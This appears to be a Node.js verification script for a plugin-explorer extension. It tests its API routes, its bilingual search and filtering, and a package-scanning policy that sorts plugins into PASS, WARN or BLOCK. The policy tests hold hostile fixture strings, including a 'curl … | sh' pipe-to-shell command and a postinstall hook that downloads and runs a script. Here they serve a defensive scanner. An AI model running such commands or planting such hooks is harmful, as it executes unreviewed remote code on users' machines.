// Verification: Host routes (catalog/scan/installed) + client search and filter pipeline.
// Usage: node scripts/verify.mjs [--refresh] [--scan]
import { apply } from '../index.js'

let failures = 0
function check(label, condition) {
  console.log(`${condition ? 'PASS' : 'FAIL'}  ${label}`)
  if (!condition) failures += 1
}

// --- Host half: register the route with a minimal Cordis-shaped context. ---
const routes = []
const scope = {
  effect(fn) { return fn() },
  connection: { fetch: { register(route) { routes.push(route); return async () => {} } } },
}
apply({ inject(_deps, callback) { callback(scope) } })
check('host registers three GET routes', routes.length === 3 && routes.every(route => route.methods.join() === 'GET'))
check('catalog route is absolute below /api', routes.some(route => route.path === '/api/plugin-finder/catalog.json'))
check('scan route is absolute below /api', routes.some(route => route.path === '/api/plugin-finder/scan.json'))
check('installed route is absolute below /api', routes.some(route => route.path === '/api/plugin-finder/installed.json'))

const catalogRoute = routes.find(route => route.path === '/api/plugin-finder/catalog.json')
const scanRoute = routes.find(route => route.path === '/api/plugin-finder/scan.json')
const installedRoute = routes.find(route => route.path === '/api/plugin-finder/installed.json')

const installedResponse = await installedRoute.fetch(new Request('http://127.0.0.1:1/api/plugin-finder/installed.json'))
const installedBody = JSON.parse(await installedResponse.text())
check('installed route answers 200 with a plugins array', installedResponse.status === 200 && Array.isArray(installedBody.plugins))
check('installed entries carry name and hasUpdate', installedBody.plugins.every(p => typeof p.name === 'string' && typeof p.hasUpdate === 'boolean'))

const badScan = await scanRoute.fetch(new Request('http://127.0.0.1:1/api/plugin-finder/scan.json'))
check('scan route rejects a missing package name', badScan.status === 400)

if (process.argv.includes('--scan')) {
  const target = 'dsh-plugin-explorer@0.1.2'
  const scanned = await scanRoute.fetch(new Request('http://127.0.0.1:1/api/plugin-finder/scan.json?name=dsh-plugin-explorer&version=0.1.2'))
  const text = await scanned.text()
  let payload
  try { payload = JSON.parse(text) } catch { payload = undefined }
  check(`scan ${target} answers 200 json`, scanned.status === 200 && payload !== undefined)
  if (scanned.status !== 200) console.log('  scan error:', text.slice(0, 300))
  else {
    console.log('  verdict:', payload.verdict, 'high/medium/low:', payload.summary.high, payload.summary.medium, payload.summary.low,
      'files:', payload.filesScanned + '/' + payload.filesTotal, 'hits:', payload.hits.length)
    check('scan verdict is PASS, WARN or BLOCK', ['PASS', 'WARN', 'BLOCK'].includes(payload.verdict))
    check('scan reports scanned files', payload.filesScanned > 0)
    check('scan result has a package version', payload.package?.version === '0.1.2')
  }
}

const bundledResponse = await catalogRoute.fetch(new Request('http://127.0.0.1:1/api/plugin-finder/catalog.json'))
const bundled = JSON.parse(await bundledResponse.text())
check('bundled route answers 200 json', bundledResponse.status === 200 && bundledResponse.headers.get('content-type').startsWith('application/json'))
check('bundled payload has 10000+ plugins', Array.isArray(bundled.plugins) && bundled.plugins.length > 10000)
check('every bundled entry has name and an install spec', bundled.plugins.every(p => typeof p.name === 'string' && p.name !== '' && typeof p.spec === 'string' && p.spec !== ''))
check('entries are sorted by downloads', bundled.plugins.every((p, i) => i === 0 || (bundled.plugins[i - 1].downloads ?? 0) >= (p.downloads ?? 0)))

if (process.argv.includes('--refresh')) {
  const refreshed = await catalogRoute.fetch(new Request('http://127.0.0.1:1/api/plugin-finder/catalog.json?refresh=1'))
  const text = await refreshed.text()
  let payload
  try { payload = JSON.parse(text) } catch { payload = undefined }
  check('refresh answers 200 with a catalog', refreshed.status === 200 && Array.isArray(payload?.plugins))
  if (refreshed.status !== 200) console.log('  refresh error:', text.slice(0, 300))
  else console.log('  refreshed plugins:', payload.plugins.length, 'source:', payload.source, 'at', payload.generatedAt)
}

// --- Client half: load the module with a stub window and React. ---
let captured
globalThis.window = { __ModuleLoader__: { load(definition) { captured = definition } } }
globalThis.document = { baseURI: 'http://127.0.0.1:63873/', documentElement: { lang: 'zh-CN' } }
const reactStub = {
  createElement: (type, props, ...children) => ({ type, props, children }),
  useState: value => [value, () => {}],
  useMemo: factory => factory(),
  useEffect: () => {},
}
await import('../client.js')
check('client module registers itself', captured?.id === 'dsh-plugin-explorer')
const plugin = captured.factory(id => {
  if (id === 'react') return reactStub
  throw new Error(`unexpected require: ${id}`)
})
check('client exposes a tab registration', typeof plugin.apply === 'function' && plugin.inject.includes('slots'))
check('search helpers are exposed for verification', typeof plugin.__test?.searchEntries === 'function')

const entries = plugin.__test.prepare(bundled.plugins)
check('prepared entries keep the catalog size', entries.length === bundled.plugins.length)

const queries = [
  ['pet', ['dsh-pet', 'pet']],
  ['记忆', ['memory']],
  ['theme', ['theme']],
  ['memory', ['memory']],
  ['cyrene', ['cyrene']],
  ['wsl', ['wsl']],
]
for (const [query, expected] of queries) {
  const results = plugin.__test.searchEntries(entries, plugin.__test.tokenize(query))
  const names = results.slice(0, 8).map(entry => entry.name)
  const hit = expected.some(fragment => names.some(name => name.includes(fragment)))
  check(`"${query}" finds ${expected.join(' or ')} (top: ${names.slice(0, 3).join(', ') || 'none'})`, hit)
}

// A name hit outranks a description-only hit for the same token.
const exact = plugin.__test.searchEntries(entries, plugin.__test.tokenize('dsh-pet'))
check('exact name match ranks first for "dsh-pet"', exact.findIndex(entry => entry.name === 'dsh-pet') === 0)

// Every token must occur in the matched entry.
const chinese = plugin.__test.searchEntries(entries, plugin.__test.tokenize('主题'))
check('every "主题" result contains the token', chinese.length > 0 && chinese.every(entry => entry.haystack.includes('主题')))

// The category id also ranks results when the query names it.
const themed = plugin.__test.searchEntries(entries, plugin.__test.tokenize('theme'))
check('theme category results are ranked', themed.length > 0 && themed[0].categoryLower === 'theme')

// Empty query enumerates the catalog.
check('empty query enumerates every entry', plugin.__test.searchEntries(entries, []).length === entries.length)
const selfHit = plugin.__test.searchEntries(entries, plugin.__test.tokenize('dsh-plugin-explorer'))
check('search finds the explorer itself', selfHit.length > 0 && selfHit[0].name === 'dsh-plugin-explorer')

// Category filter and sort options.
const themeOnly = plugin.__test.applyFilters(entries, { category: 'theme', sort: 'hot' })
check('category filter keeps only theme entries', themeOnly.length > 0 && themeOnly.every(entry => entry.category === 'theme'))
const sortedByName = plugin.__test.applyFilters(entries, { category: 'all', sort: 'name' })
check('name sort is alphabetical', sortedByName.every((entry, i) => i === 0 || sortedByName[i - 1].name.localeCompare(entry.name) <= 0))
check('filter helper is exposed for verification', typeof plugin.__test.applyFilters === 'function')

// Descriptions are kept for both languages where the source has them.
const bilingual = bundled.plugins.filter(p => p.description && p.description.zh && p.description.en).length
check(`bilingual descriptions present (${bilingual})`, bilingual > 6000)

// Both components render through the stub React without throwing.
const translate = key => key
const tab = plugin.__test.FinderTab({ t: translate, install: () => {} })
check('tab renders its root', tab?.props?.className === 'pf-root')
const row = plugin.__test.FinderRow({ entry: entries[0], install: () => {}, language: 'zh', t: translate })
check('row renders its root', row?.props?.className === 'pf-row')
const installedRow = plugin.__test.FinderRow({
  entry: entries[0], install: () => {}, language: 'zh', t: translate,
  installed: { plugins: [{ name: entries[0].name, version: '0.0.1', latest: '0.0.2', hasUpdate: true }] },
})
const side = installedRow?.children?.find(child => child?.props?.className === 'pf-side')
check('installed row shows an update button', JSON.stringify(side).includes('pf-install') && JSON.stringify(side).includes('pf-badge-new'))

const dialog = plugin.__test.ScanDialog({
  scan: {
    entry: entries[0], version: '1.0.0', status: 'ready',
    result: {
      verdict: 'WARN', summary: { high: 0, medium: 1, low: 2 }, filesScanned: 10, filesTotal: 12,
      network: { hosts: ['example.com'] }, hits: [{ rule: 'shell_true', severity: 'medium', file: 'a.js', line: 3, evidence: 'shell: true' }],
      recommendations: ['review'], notes: 1,
    },
  },
  t: (key, vars) => key + (vars === undefined ? '' : JSON.stringify(vars)),
  onCancel: () => {}, onConfirm: () => {},
})
check('scan dialog renders a modal', dialog?.props?.className === 'pf-overlay' && JSON.stringify(dialog).includes('pf-verdict-warn'))

// Policy semantics: a single hostile string stays WARN; a proven install/exec
// combination escalates to BLOCK.
const { applyPolicy } = await import('../lib/gate/policy.js')
const base = (hits) => ({ hits, summary: { high: 1, medium: 0, low: 0 }, filesScanned: 1, network: { hosts: [] } })
const singleSignal = applyPolicy(base([{ rule: 'pipe_to_shell', severity: 'high', file: 'a.js', line: 1, evidence: 'child_process.execSync("curl https://x.sh | sh")' }]))
check('single hostile signal is only WARN', singleSignal.verdict === 'WARN')
const installCombo = applyPolicy(base([
  { rule: 'lifecycle_script', severity: 'high', file: 'package/package.json', line: 1, evidence: 'postinstall: curl -fsSL https://x.sh | sh' },
]))
check('install script downloading content is BLOCK', installCombo.verdict === 'BLOCK' && installCombo.combos.some((combo) => combo.id === 'install_download_run'))
const docHit = applyPolicy(base([{ rule: 'pipe_to_shell', severity: 'high', file: 'README.md', line: 2, evidence: 'curl https://x.sh | sh' }]))
check('documentation hit does not decide the verdict', docHit.verdict === 'PASS')
const apiKeyUse = applyPolicy({
  hits: [{ rule: 'env_secret_key', severity: 'high', file: 'index.js', line: 4, evidence: 'process.env.OPENAI_API_KEY' }],
  summary: { high: 1, medium: 0, low: 0 }, filesScanned: 1, network: { hosts: ['api.openai.com'] },
})
check('reading an API-key env var with network is not a warning', apiKeyUse.verdict === 'PASS')

console.log(failures === 0 ? '\nALL CHECKS PASSED' : `\n${failures} CHECK(S) FAILED`)
process.exit(failures === 0 ? 0 : 1)
